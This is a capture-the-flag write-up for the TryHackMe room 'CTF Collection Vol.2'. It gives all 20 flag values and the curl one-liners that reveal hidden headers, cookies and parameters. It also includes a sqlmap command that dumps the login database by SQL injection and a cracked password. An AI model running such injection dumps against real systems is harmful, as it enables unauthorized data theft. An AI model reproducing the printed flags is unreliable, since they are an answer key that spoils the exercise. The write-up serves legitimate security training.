# TryHackMe — CTF Collection Vol.2

> DesKel's "360 No Scope" — one deliberately seizure-inducing web app (`cybercrafted`-style chaos) hiding **20 easter eggs**. No root to get; the whole room is web-recon trivia: headers, cookies, user-agents, referers, hidden params, encodings, source comments, a fake jQuery, two mini-games, and a dash of SQLi. Flags are static.

## Recon

```
22/tcp  OpenSSH 5.9p1
80/tcp  Apache 2.2.22 / PHP 5.3.10 — title "360 No Scope!"
```

Content discovery (`-x php,txt,bak`): `/login/`, `/free_sub`, `/ready/`, `/game1/`, `/game2/`, `/small`, `/cat`, `/button`, `/iphone`, `/who`, `/static`, `jquery-9.1.2.js`, and a `robots.txt` with a long encoded `Disallow`.

> Warning: the page uses a flashing `static.gif` background — strip the `<style>` block (or `curl`) if you're photosensitive.

## The 20 eggs

| # | Flag | How to get it |
|---|------|---------------|
| 1 | `THM{4u70b07_r0ll_0u7}` | `robots.txt` first line is a hex blob → `curl -s .../robots.txt \| head -1 \| xxd -r -p` |
| 2 | `THM{f4ll3n_b453}` | The `Disallow` path is base64 nested several layers (URL-decode `%3D`→`=`, strip spaces, decode repeatedly) → `DesKel_secret_base` → visit `/DesKel_secret_base/` |
| 3 | `THM{y0u_c4n'7_533_m3}` | Hidden `<p>` in `/login/` page source (`curl -s .../login/ \| grep -i THM`) |
| 4 | `THM{1nj3c7_l1k3_4_b055}` | Time-based SQLi on the login POST — `sqlmap -u .../login/index.php --data 'username=a&password=b' --dump` (table `nothing_inside`) |
| 5 | `THM{wh47_d1d_17_c057_70_cr4ck_7h3_5ql}` | SQLi dump the `user` table, crack the hash (→ `cutie`), log in with it |
| 6 | `THM{l37'5_p4r7y_h4rd}` | Custom `Busted:` **response header** (`curl -sI .../`) |
| 7 | `THM{w3lc0m3!_4nd_w3lc0m3}` | Flip the cookie: `curl -s .../ -H 'Cookie: Invited=1'` |
| 8 | `THM{h3y_r1ch3r_wh3r3_15_my_k1dn3y}` | Request with an **iPhone Safari User-Agent** (`curl -A "...iPhone...Safari..." .../`) |
| 9 | `THM{60nn4_60_f457}` | HTML comment on `/ready/` — grab it before the fast meta-refresh (`curl -s .../ready/`) |
| 10 | `THM{50rry_dud3}` | Set a TryHackMe `Referer` on `/free_sub/`: `curl -s -e "https://www.tryhackme.com" .../free_sub/` |
| 11 | `THM{366y_b4k3y}` | Hidden menu: POST `dinner=egg` to `/` |
| 12 | `THM{h1dd3n_j5_f1l3}` | Hex string in the fake `jquery-9.1.2.js` (the `ahem()` function) → decode hex |
| 13 | `THM{1_c4n'7_b3l13v3_17}` | `/ready/gone.php` — the page the #9 meta-refresh sends you to |
| 14 | `THM{d1r3c7_3mb3d}` | Base64 PNG inside an HTML comment on `/` — decode it; the flag is drawn in the image |
| 15 | `THM{ju57_4_64m3}` | `/game1/` puzzle → answer `GameOver` |
| 16 | `THM{73mp3r_7h3_h7ml}` | `/game2/` — POST all three button params in one request |
| 17 | `THM{j5_j5_k3p_d3c0d3}` | Binary string in the `catz()` JS function → binary → hex → ASCII |
| 18 | `THM{70ny_r0ll_7h3_366}` | Request header `egg: Yes` to `/` (`curl -s -H 'egg: Yes' .../`) |
| 19 | `THM{700_5m4ll_3yy}` | Visible text in the `/small` PNG |
| 20 | `THM{17_w45_m3_4ll_4l0n6}` | The page hints creds `DesKel:heIsDumb` — POST `username=DesKel&password=heIsDumb` to `/` |

### Decoding the robots.txt path (Egg 2)

```bash
P='VlNCcElF...PQ%3D%3D'          # the Disallow value
echo "$P" | sed 's/%3D/=/g' | base64 -d \
  | sed 's/%3D/=/g' | base64 -d | tr -d ' ' | base64 -d | tr -d ' ' | base64 -d
# -> DesKel_secret_base
```

### One-liners for the action eggs

```bash
IP=<target-ip>
curl -s http://$IP/robots.txt | head -1 | xxd -r -p            # 1
curl -sI http://$IP/ | grep -i busted                          # 6
curl -s http://$IP/ -H 'Cookie: Invited=1' | grep -i THM       # 7
curl -s -A "Mozilla/5.0 (iPhone; CPU iPhone OS 13_1_2 like Mac OS X) AppleWebKit/605.1.15 Version/13.0 Mobile Safari/604.1" http://$IP/ | grep -i THM   # 8
curl -s -e "https://www.tryhackme.com" http://$IP/free_sub/ | grep -i THM   # 10
curl -s --data 'dinner=egg' http://$IP/ | grep -i THM          # 11
curl -s -H 'egg: Yes' http://$IP/ | grep -i THM                # 18
curl -s --data 'username=DesKel&password=heIsDumb' http://$IP/ | grep -i THM # 20
```

## Takeaways

- **Every HTTP primitive is an attack surface.** This room is a checklist of where web secrets hide: response headers, cookies, User-Agent, Referer, request headers, hidden form params, `robots.txt`, source comments, embedded JS, and encoded blobs. Worth revisiting as a recon reminder.
- **Read the JS you're served.** `jquery-9.1.2.js` isn't jQuery — a renamed/fake script hid two eggs (`ahem()` hex, `catz()` binary).
- **Decode in layers.** The `robots.txt` path was base64 wrapped several times with URL-encoded padding and spaces between chars — peel one layer at a time.
- Only one egg (4/5) needed real tooling (`sqlmap`); the rest are pure HTTP craft.
